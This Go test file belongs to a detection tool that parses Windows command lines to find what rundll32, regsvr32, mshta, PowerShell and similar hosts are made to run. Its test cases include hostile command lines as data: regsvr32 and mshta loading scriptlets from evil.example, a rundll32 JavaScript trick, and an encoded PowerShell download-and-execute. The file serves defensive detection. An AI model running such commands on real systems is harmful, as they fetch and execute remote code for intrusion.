package hosted

import (
	"strings"
	"testing"
)

var files = map[string]bool{}

// links are paths ABA can't tell about: a link is in the way.
var links = map[string]bool{strings.ToLower(`C:\Users\bob\Downloads\linked.dll`): true,
	// A PATH folder that's a junction (Oracle Java's javapath).
	strings.ToLower(`C:\ProgramData\Oracle\Java\javapath\path.dll`): true, strings.ToLower(`C:\ProgramData\Oracle\Java\javapath\nowhere.dll`): true}

func init() {
	for _, f := range []string{
		`C:\Windows\System32\shell32.dll`, `C:\Windows\System32\mshtml.dll`, `C:\Windows\System32\advpack.dll`,
		`C:\Windows\System32\url.dll`, `C:\Windows\System32\scrobj.dll`, `C:\Windows\System32\zipfldr.dll`,
		`C:\Windows\System32\desk.cpl`, `C:\Windows\System32\comres.dll`, `C:\Windows\SysWOW64\shell32.dll`,
		`C:\Users\bob\AppData\Local\Temp\evil.dll`, `C:\Users\bob\Downloads\x.dll`, `C:\Users\bob\Downloads\payload.cpl`,
		`C:\Users\bob\AppData\Roaming\a b\c.dll`, `C:\Users\bob\file.txt:evil.dll`, `C:\Users\bob\Downloads\run.vbs`,
		`C:\Users\bob\Downloads\a.hta`, `C:\Users\bob\Downloads\s.ps1`, `C:\Users\bob\Downloads\noext`,
		`C:\Users\bob\AppData\Local\Temp\abc.tmp`, `C:\Users\bob\AppData\Local\com.dll`, `C:\Users\bob\AppData\Local\server.exe`, `C:\Tools\path.dll`, `C:\Tools\linked.dll`,
		`C:\Users\bob\Downloads\x.sct`, `C:\Users\bob\a,b\comma.dll`, `D:\stuff\d.dll`,
	} {
		files[strings.ToLower(f)] = true
	}
}

func env() Env {
	return Env{
		WinDir: `C:\Windows`, HostDir: `C:\Windows\System32`, Cwd: `C:\Users\bob\Downloads`, Path: []string{`C:\ProgramData\Oracle\Java\javapath`, `C:\Tools`},
		IsFile: func(p string) (bool, string) {
			if links[strings.ToLower(p)] {
				return false, "it's reached through a link"
			}
			return files[strings.ToLower(p)], ""
		},
		CLSID: func(id string, local bool) string {
			switch {
			case local && strings.EqualFold(id, "{11111111-2222-3333-4444-555555555555}"):
				return `"C:\Users\bob\AppData\Local\server.exe" -Embedding`
			case strings.EqualFold(id, "{11111111-2222-3333-4444-555555555555}"):
				return `C:\Users\bob\AppData\Local\com.dll`
			case strings.EqualFold(id, "{33333333-2222-3333-4444-555555555555}"):
				return `%APPDATA%\x\com.dll`
			}
			return ""
		},
	}
}

func TestFind(t *testing.T) {
	r32 := `C:\Windows\System32\rundll32.exe`
	cases := []struct {
		name, image, cmd string
		want             *Target
	}{
		{"comma entry", r32, `rundll32.exe C:\Users\bob\AppData\Local\Temp\evil.dll,Start`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\AppData\Local\Temp\evil.dll`, Entry: "Start"}},
		{"quoted program and space", r32, `"C:\Windows\System32\rundll32.exe" "C:\Users\bob\AppData\Roaming\a b\c.dll",DllRegisterServer`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\AppData\Roaming\a b\c.dll`, Entry: "DllRegisterServer"}},
		{"space instead of comma", r32, `rundll32 C:\Users\bob\AppData\Local\Temp\evil.dll Start arg1`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\AppData\Local\Temp\evil.dll`, Entry: "Start"}},
		{"ordinal", r32, `rundll32.exe C:\Users\bob\AppData\Local\Temp\abc.tmp,#1`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\AppData\Local\Temp\abc.tmp`, Entry: "#1"}},
		{"relative to the folder it runs in", r32, `rundll32.exe x.dll,Run`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\Downloads\x.dll`, Entry: "Run"}},
		{"no extension gets .dll", r32, `rundll32 x,Run`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\Downloads\x.dll`, Entry: "Run"}},
		{"trailing dot: no extension added", r32, `rundll32 noext.,Run`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\Downloads\noext`, Entry: "Run"}},
		{"dot-dot", r32, `rundll32.exe ..\AppData\Local\Temp\evil.dll,Start`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\AppData\Local\Temp\evil.dll`, Entry: "Start"}},
		{"dot-dot never above the root", r32, `rundll32.exe C:\..\..\..\Users\bob\Downloads\x.dll,S`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\Downloads\x.dll`, Entry: "S"}},
		{"forward slashes", r32, `rundll32.exe C:/Users/bob/Downloads/x.dll,S`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\Downloads\x.dll`, Entry: "S"}},
		{"a link in the way stops the search", r32, `rundll32 linked.dll,Go`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\Downloads\linked.dll`, Entry: "Go", Skip: "it's reached through a link"}},
		{"a link in the way: absolute path", r32, `rundll32 C:\Users\bob\Downloads\linked.dll,Go`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\Downloads\linked.dll`, Entry: "Go", Skip: "it's reached through a link"}},
		{"a link in PATH is passed over, and said", r32, `rundll32 path.dll,Go`,
			&Target{Kind: KindDLL, Path: `C:\Tools\path.dll`, Entry: "Go", LinkedBefore: `C:\ProgramData\Oracle\Java\javapath`}},
		{"a link in PATH, found nowhere else: said", r32, `rundll32 nowhere.dll,Go`,
			&Target{Kind: KindDLL, Path: `C:\ProgramData\Oracle\Java\javapath\nowhere.dll`, Entry: "Go", Skip: "it's reached through a link"}},
		{"bare name from PATH", r32, `rundll32 path.dll,Go`,
			&Target{Kind: KindDLL, Path: `C:\Tools\path.dll`, Entry: "Go", LinkedBefore: `C:\ProgramData\Oracle\Java\javapath`}},
		{"root of the current drive", r32, `rundll32 \Users\bob\Downloads\x.dll,S`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\Downloads\x.dll`, Entry: "S"}},
		{"another drive's current folder", r32, `rundll32 D:stuff\d.dll,S`,
			&Target{Kind: KindDLL, Path: `D:\stuff\d.dll`, Entry: "S"}},
		{"alternate data stream", r32, `rundll32 "C:\Users\bob\file.txt:evil.dll",Start`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\file.txt:evil.dll`, Entry: "Start"}},
		{"comma in a quoted path", r32, `rundll32 "C:\Users\bob\a,b\comma.dll",X`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\a,b\comma.dll`, Entry: "X"}},
		{"long path prefix", r32, `rundll32 \\?\C:\Users\bob\Downloads\x.dll,S`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\Downloads\x.dll`, Entry: "S"}},
		{"UNC is never looked at", r32, `rundll32 \\evil.example\share\x.dll,S`,
			&Target{Kind: KindDLL, Path: `\\evil.example\share\x.dll`, Entry: "S", Remote: true}},
		{"WebDAV is never looked at", r32, `rundll32.exe \\evil.example@SSL\DavWWWRoot\x.dll,S`,
			&Target{Kind: KindDLL, Path: `\\evil.example@SSL\DavWWWRoot\x.dll`, Entry: "S", Remote: true}},
		{"UNC long form", r32, `rundll32 \\?\UNC\evil\share\x.dll,S`,
			&Target{Kind: KindDLL, Path: `\\?\UNC\evil\share\x.dll`, Entry: "S", Remote: true}},
		{"pipe is never opened", r32, `rundll32 \\.\pipe\evil,S`,
			&Target{Kind: KindDLL, Path: `\\.\pipe\evil.dll`, Entry: "S", Remote: true}},
		{"global root", r32, `rundll32 \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\x.dll,S`,
			&Target{Kind: KindDLL, Path: `\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\x.dll`, Entry: "S", Remote: true}},
		{"deleted since", r32, `rundll32 C:\Users\bob\AppData\Local\Temp\gone.dll,S`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\AppData\Local\Temp\gone.dll`, Entry: "S", Missing: true}},
		{"a Windows DLL on its own", r32, `rundll32.exe shell32.dll,SHCreateLocalServerRunDll {9aa46009-3ce0-458a-a354-715610a075e6}`,
			&Target{Kind: KindDLL, Path: `C:\Windows\System32\shell32.dll`, Entry: "SHCreateLocalServerRunDll"}},
		{"32-bit rundll32 looks in SysWOW64", `C:\Windows\SysWOW64\rundll32.exe`, `rundll32 shell32.dll,Foo`,
			&Target{Kind: KindDLL, Path: `C:\Windows\SysWOW64\shell32.dll`, Entry: "Foo"}},
		{"control panel add-on", r32, `rundll32.exe shell32.dll,Control_RunDLL payload.cpl`,
			&Target{Kind: KindCPL, Path: `C:\Users\bob\Downloads\payload.cpl`, Via: "shell32.dll,Control_RunDLL"}},
		{"control panel add-on with a tab", r32, `rundll32.exe shell32.dll,Control_RunDLL "C:\Users\bob\Downloads\payload.cpl",@0,1`,
			&Target{Kind: KindCPL, Path: `C:\Users\bob\Downloads\payload.cpl`, Via: "shell32.dll,Control_RunDLL"}},
		{"Windows' own control panel add-on", r32, `rundll32.exe shell32.dll,Control_RunDLL desk.cpl,,0`,
			&Target{Kind: KindCPL, Path: `C:\Windows\System32\desk.cpl`, Via: "shell32.dll,Control_RunDLL"}},
		{"advpack RegisterOCX", r32, `rundll32.exe advpack.dll,RegisterOCX C:\Users\bob\AppData\Local\Temp\evil.dll`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\AppData\Local\Temp\evil.dll`, Via: "advpack.dll,RegisterOCX"}},
		{"url.dll opens a file", r32, `rundll32.exe url.dll,FileProtocolHandler C:\Users\bob\Downloads\a.hta`,
			&Target{Kind: KindFile, Path: `C:\Users\bob\Downloads\a.hta`, Via: "url.dll,FileProtocolHandler"}},
		{"url.dll opens a URL", r32, `rundll32.exe url.dll,OpenURL https://evil.example/x.hta`,
			&Target{Kind: KindURL, Path: `https://evil.example/x.hta`, Via: "url.dll,OpenURL"}},
		{"javascript trick", r32, `rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();GetObject("script:https://evil.example/x")`,
			&Target{Kind: KindCode, Via: "mshtml.dll,RunHTMLApplication", Code: `;document.write();GetObject("script:https://evil.example/x")`}},
		{"-sta COM object", r32, `rundll32.exe -sta {11111111-2222-3333-4444-555555555555}`,
			&Target{Kind: KindCOM, CLSID: "{11111111-2222-3333-4444-555555555555}", Path: `C:\Users\bob\AppData\Local\com.dll`}},
		{"-localserver unknown COM object", r32, `rundll32.exe -localserver {22222222-2222-3333-4444-555555555555}`,
			&Target{Kind: KindCOM, CLSID: "{22222222-2222-3333-4444-555555555555}"}},
		{"-localserver reads LocalServer32", r32, `rundll32.exe -localserver {11111111-2222-3333-4444-555555555555}`,
			&Target{Kind: KindCOM, CLSID: "{11111111-2222-3333-4444-555555555555}", Path: `C:\Users\bob\AppData\Local\server.exe`}},
		{"COM in the person's own folders, unplaced", r32, `rundll32.exe -sta {33333333-2222-3333-4444-555555555555}`,
			&Target{Kind: KindCOM, CLSID: "{33333333-2222-3333-4444-555555555555}", Path: `%APPDATA%\x\com.dll`,
				Skip: "it names a folder from the person's own settings that ABA couldn't work out"}},
		{"nothing to run", r32, `rundll32.exe`, nil},
		{"only spaces", r32, `rundll32.exe    `, nil},

		{"regsvr32", `C:\Windows\System32\regsvr32.exe`, `regsvr32 /s C:\Users\bob\AppData\Local\Temp\evil.dll`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\AppData\Local\Temp\evil.dll`}},
		{"regsvr32 squiblydoo", `C:\Windows\System32\regsvr32.exe`, `regsvr32.exe /s /n /u /i:http://evil.example/file.sct scrobj.dll`,
			&Target{Kind: KindURL, Path: `http://evil.example/file.sct`, Via: "scrobj.dll"}},
		{"regsvr32 local scriptlet", `C:\Windows\System32\regsvr32.exe`, `regsvr32 /u /n /s "/i:C:\Users\bob\Downloads\x.sct" scrobj.dll`,
			&Target{Kind: KindScript, Path: `C:\Users\bob\Downloads\x.sct`, Via: "scrobj.dll"}},
		{"regsvr32 dash options", `C:\Windows\System32\regsvr32.exe`, `regsvr32 -s -u x.dll`,
			&Target{Kind: KindDLL, Path: `C:\Users\bob\Downloads\x.dll`}},

		{"mshta file", `C:\Windows\System32\mshta.exe`, `mshta.exe "C:\Users\bob\Downloads\a.hta"`,
			&Target{Kind: KindScript, Path: `C:\Users\bob\Downloads\a.hta`}},
		{"mshta relative", `C:\Windows\System32\mshta.exe`, `mshta a.hta`,
			&Target{Kind: KindScript, Path: `C:\Users\bob\Downloads\a.hta`}},
		{"mshta URL", `C:\Windows\System32\mshta.exe`, `mshta https://evil.example/x.hta`,
			&Target{Kind: KindURL, Path: `https://evil.example/x.hta`}},
		{"mshta vbscript", `C:\Windows\System32\mshta.exe`, `mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""calc"":close")`,
			&Target{Kind: KindCode, Code: `vbscript:Execute("CreateObject(""WScript.Shell"").Run ""calc"":close")`}},

		{"wscript", `C:\Windows\System32\wscript.exe`, `"C:\Windows\System32\WScript.exe" //B //Nologo "C:\Users\bob\Downloads\run.vbs" /arg`,
			&Target{Kind: KindScript, Path: `C:\Users\bob\Downloads\run.vbs`}},
		{"cscript relative", `C:\Windows\System32\cscript.exe`, `cscript //E:vbscript run.vbs`,
			&Target{Kind: KindScript, Path: `C:\Users\bob\Downloads\run.vbs`}},

		{"powershell -File", `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\Users\bob\Downloads\s.ps1`,
			&Target{Kind: KindScript, Path: `C:\Users\bob\Downloads\s.ps1`}},
		{"powershell -f relative", `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `powershell -ep bypass -f .\s.ps1`,
			&Target{Kind: KindScript, Path: `C:\Users\bob\Downloads\s.ps1`}},
		{"powershell -enc", `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `powershell -nop -w hidden -enc SQBFAFgAIAAoAGkAdwByACkA`,
			&Target{Kind: KindCode, Code: `IEX (iwr)`}},
		{"powershell -Command is left alone", `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `powershell -Command "Get-ChildItem"`, nil},
		{"powershell positional command", `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `powershell Get-ChildItem`, nil},
		{"powershell positional script path", `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `powershell -ep bypass .\s.ps1`,
			&Target{Kind: KindScript, Path: `C:\Users\bob\Downloads\s.ps1`}},
		{"powershell & 'script'", `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `powershell -nop & 'C:\Users\bob\Downloads\s.ps1'`,
			&Target{Kind: KindScript, Path: `C:\Users\bob\Downloads\s.ps1`}},
		{"powershell en dash -File", `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, "powershell \u2013ExecutionPolicy Bypass \u2013File s.ps1",
			&Target{Kind: KindScript, Path: `C:\Users\bob\Downloads\s.ps1`}},
		{"pwsh em dash -f", `C:\Program Files\PowerShell\7\pwsh.exe`, "pwsh \u2014f s.ps1",
			&Target{Kind: KindScript, Path: `C:\Users\bob\Downloads\s.ps1`}},
		{"pwsh positional is a file", `C:\Program Files\PowerShell\7\pwsh.exe`, `pwsh -NoLogo s.ps1`,
			&Target{Kind: KindScript, Path: `C:\Users\bob\Downloads\s.ps1`}},
		{"powershell -File stdin", `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `powershell -File -`, nil},

		{"not a host program", `C:\Users\bob\Downloads\stealer.exe`, `stealer.exe C:\Users\bob\Downloads\x.dll,Start`, nil},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			e := env()
			if strings.Contains(strings.ToLower(c.image), "syswow64") {
				e.HostDir = `C:\Windows\SysWOW64`
			}
			got := Find(c.image, c.cmd, e)
			if (got == nil) != (c.want == nil) {
				t.Fatalf("Find(%q) = %+v, want %+v", c.cmd, got, c.want)
			}
			if got != nil && *got != *c.want {
				t.Fatalf("Find(%q)\n got %+v\nwant %+v", c.cmd, *got, *c.want)
			}
		})
	}
}

// Hostile command lines: never a panic, never a huge field, never a file
// looked at that isn't a plain path on a drive.
func TestFindHostile(t *testing.T) {
	asked := []string{}
	e := env()
	e.IsFile = func(p string) (bool, string) {
		asked = append(asked, p)
		return files[strings.ToLower(p)], ""
	}
	long := strings.Repeat("A", 200000)
	for _, cmd := range []string{
		`rundll32 ` + long + `,` + long,
		`rundll32 "` + long,
		`rundll32 "C:\x\"" ",,,,`,
		`rundll32 """""""`,
		`rundll32 ,`,
		`rundll32 ,Entry`,
		`rundll32 "",Entry`,
		`rundll32 \\`,
		`rundll32 \\?\`,
		`rundll32 \\.\C:`,
		`rundll32 C:`,
		`rundll32 -sta`,
		`rundll32 -sta {not-a-clsid}`,
		`rundll32 shell32.dll,Control_RunDLL`,
		`rundll32 shell32.dll,Control_RunDLL \\evil\share\x.cpl`,
		`rundll32 javascript:` + long,
		"rundll32 \xff\xfe,\x00",
		`rundll32 C:\Users\bob\Downloads\x.dll,` + "\u202e" + `Start`,
		`regsvr32 /i:` + long + ` scrobj.dll`,
		`regsvr32`,
		`powershell -enc ` + long,
		`powershell -enc !!!notbase64`,
		`powershell -File`,
		`mshta`,
		`mshta "`,
		`wscript //B`,
	} {
		for _, img := range []string{`C:\Windows\System32\rundll32.exe`, `C:\Windows\System32\regsvr32.exe`, `C:\Windows\System32\mshta.exe`,
			`C:\Windows\System32\wscript.exe`, `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`} {
			got := Find(img, cmd, e)
			if got == nil {
				continue
			}
			for _, f := range []string{got.Path, got.Entry, got.Via, got.CLSID} {
				if len(f) > maxField {
					t.Fatalf("Find(%s, %.40q): field of %d bytes", img, cmd, len(f))
				}
			}
			if n := len([]rune(got.Code)); n > maxCode+1 {
				t.Fatalf("Find(%s, %.40q): code of %d characters", img, cmd, n)
			}
		}
	}
	for _, p := range asked {
		if len(p) < 3 || p[1] != ':' || p[2] != '\\' {
			t.Errorf("looked at %.60q: not a plain path on a drive", p)
		}
		if strings.Contains(p, `\..\`) || strings.HasSuffix(p, `\..`) {
			t.Errorf("looked at %.60q: not folded", p)
		}
	}
}

// Without IsFile nothing is looked for: the alert's first version, from the
// command line alone.
func TestFindLexical(t *testing.T) {
	e := env()
	e.IsFile = nil
	r32 := `C:\Windows\System32\rundll32.exe`
	for cmd, want := range map[string]Target{
		`rundll32 helper.dll,Start`: {Kind: KindDLL, Path: "helper.dll", Entry: "Start", Unchecked: true},
		`rundll32 "..\x\h.dll",S`:   {Kind: KindDLL, Path: `C:\Users\bob\x\h.dll`, Entry: "S", Unchecked: true},
		`rundll32 \\evil\s\x.dll,S`: {Kind: KindDLL, Path: `\\evil\s\x.dll`, Entry: "S", Remote: true},
	} {
		got := Find(r32, cmd, e)
		if got == nil || *got != want {
			t.Errorf("Find(%q) = %+v, want %+v", cmd, got, want)
		}
	}
}

func TestNextArg(t *testing.T) {
	for _, c := range []struct {
		in   string
		want []string
	}{
		{`a b  c`, []string{"a", "b", "c"}},
		{`"a b" c`, []string{"a b", "c"}},
		{`a"b c"d e`, []string{"ab cd", "e"}},
		{`\"a\" b`, []string{`"a"`, "b"}},
		{`a\\"b c" d`, []string{`a\b c`, "d"}},
		{`C:\dir\ x`, []string{`C:\dir\`, "x"}},
		{`"say ""hi""" x`, []string{`say "hi"`, "x"}},
	} {
		got := args(c.in, 10)
		if strings.Join(got, "|") != strings.Join(c.want, "|") {
			t.Errorf("args(%q) = %q, want %q", c.in, got, c.want)
		}
	}
}

func TestFindRuntimes(t *testing.T) {
	py := `C:\Users\bob\AppData\Local\Programs\Python\Python313\python.exe`
	steal := `C:\Users\bob\Downloads\steal.py`
	files[strings.ToLower(steal)] = true
	files[strings.ToLower(`C:\Users\bob\Downloads\a.au3`)] = true
	for _, c := range []struct {
		name, image, cmd, want string
	}{
		{"python script", py, `python.exe C:\Users\bob\Downloads\steal.py --go`, steal},
		{"pythonw relative, after options", `C:\Python\pythonw.exe`, `pythonw -u -W ignore steal.py`, steal},
		{"py launcher with version", `C:\Windows\py.exe`, `py -3.12 "C:\Users\bob\Downloads\steal.py"`, steal},
		{"python -c", py, `python -c "import os"`, ""},
		{"python -m", py, `python -m http.server`, ""},
		{"python cluster with c", py, `python -uc "print(1)"`, ""},
		{"python from input", py, `python -`, ""},
		{"python alone", py, `python`, ""},
		{"node script", `C:\Program Files\nodejs\node.exe`, `node C:\Users\bob\Downloads\steal.py`, steal},
		{"node -e", `C:\Program Files\nodejs\node.exe`, `node -e "x"`, ""},
		{"php -f", `C:\php\php.exe`, `php -f C:\Users\bob\Downloads\steal.py`, steal},
		{"AutoIt", `C:\x\AutoIt3.exe`, `AutoIt3.exe /ErrorStdOut a.au3`, `C:\Users\bob\Downloads\a.au3`},
		{"AutoIt execute script", `C:\x\AutoIt3_x64.exe`, `AutoIt3_x64.exe /AutoIt3ExecuteScript C:\Users\bob\Downloads\a.au3`, `C:\Users\bob\Downloads\a.au3`},
	} {
		got := Find(c.image, c.cmd, env())
		switch {
		case c.want == "" && got != nil:
			t.Errorf("%s: %+v, want none", c.name, got)
		case c.want != "" && (got == nil || got.Kind != KindScript || !strings.EqualFold(got.Path, c.want) || got.Missing):
			t.Errorf("%s: %+v, want script %s", c.name, got, c.want)
		}
	}
	for _, h := range []string{py, `C:\x\pyw.exe`, `node.exe`, `C:\x\AutoHotkey64.exe`} {
		if !Host(h) {
			t.Errorf("Host(%s) = false", h)
		}
	}
	if Host(`C:\x\notepad.exe`) {
		t.Error("notepad is a host")
	}
}

func TestBatchAndTools(t *testing.T) {
	env := Env{WinDir: `C:\Windows`, Cwd: `C:\Users\u\Downloads`}
	for _, c := range []struct{ cmd, want string }{
		{`cmd /c grab.bat`, `C:\Users\u\Downloads\grab.bat`},
		{`C:\Windows\system32\cmd.exe /c ""C:\Users\u\Desktop\a b\grab.bat" "`, `C:\Users\u\Desktop\a b\grab.bat`},
		{`cmd.exe /d /q /C "C:\x\steal.CMD" arg`, `C:\x\steal.CMD`},
		{`cmd /e:on /v:on /k C:\x\s.bat`, `C:\x\s.bat`},
		{`cmd /c copy a b`, ``},
		{`cmd /c start x.bat`, ``},
		{`cmd`, ``},
		{`"C:\Windows\System32\cmd.exe" `, ``},
	} {
		got := ""
		if tg := Find(`C:\Windows\System32\cmd.exe`, c.cmd, env); tg != nil {
			if tg.Kind != KindScript {
				t.Errorf("%s: kind %s", c.cmd, tg.Kind)
			}
			got = tg.Path
		}
		if got != c.want {
			t.Errorf("%s: %q, want %q", c.cmd, got, c.want)
		}
	}
	for img, want := range map[string]bool{
		`C:\Windows\System32\xcopy.exe`: true, `C:\WINDOWS\system32\certutil.exe`: true, `C:\Windows\SysWOW64\robocopy.exe`: true,
		`C:\Windows\System32\curl.exe`: true, `C:\Users\u\Downloads\xcopy.exe`: false, `C:\Windows\System32\notepad.exe`: false,
		`C:\Windows\System32\cmd.exe`: false,
	} {
		if Tool(img) != want {
			t.Errorf("Tool(%s) = %v", img, !want)
		}
	}
	for _, c := range []struct {
		img, cmd string
		want     bool
	}{
		{`C:\Windows\System32\cmd.exe`, `cmd /c xcopy a b`, true},
		{`C:\Windows\System32\cmd.exe`, `cmd /c x.bat`, false}, // (a script: named, not passed through)
		{`C:\Windows\System32\cmd.exe`, `"C:\Windows\system32\cmd.exe" `, false},
		{`C:\Windows\System32\cmd.exe`, `cmd /k`, false},
		{`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `powershell -NoP -c "robocopy a b"`, true},
		{`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `powershell -EncodedCommand AAAA`, true},
		{`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `powershell -NoLogo`, false},
		{`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" `, false},
		{`C:\Program Files\PowerShell\7\pwsh.exe`, `pwsh -File x.ps1`, false},
		{`C:\Windows\explorer.exe`, `C:\Windows\Explorer.EXE`, false},
	} {
		if got := PassesOn(c.img, c.cmd); got != c.want {
			t.Errorf("PassesOn(%s) = %v", c.cmd, got)
		}
	}
}
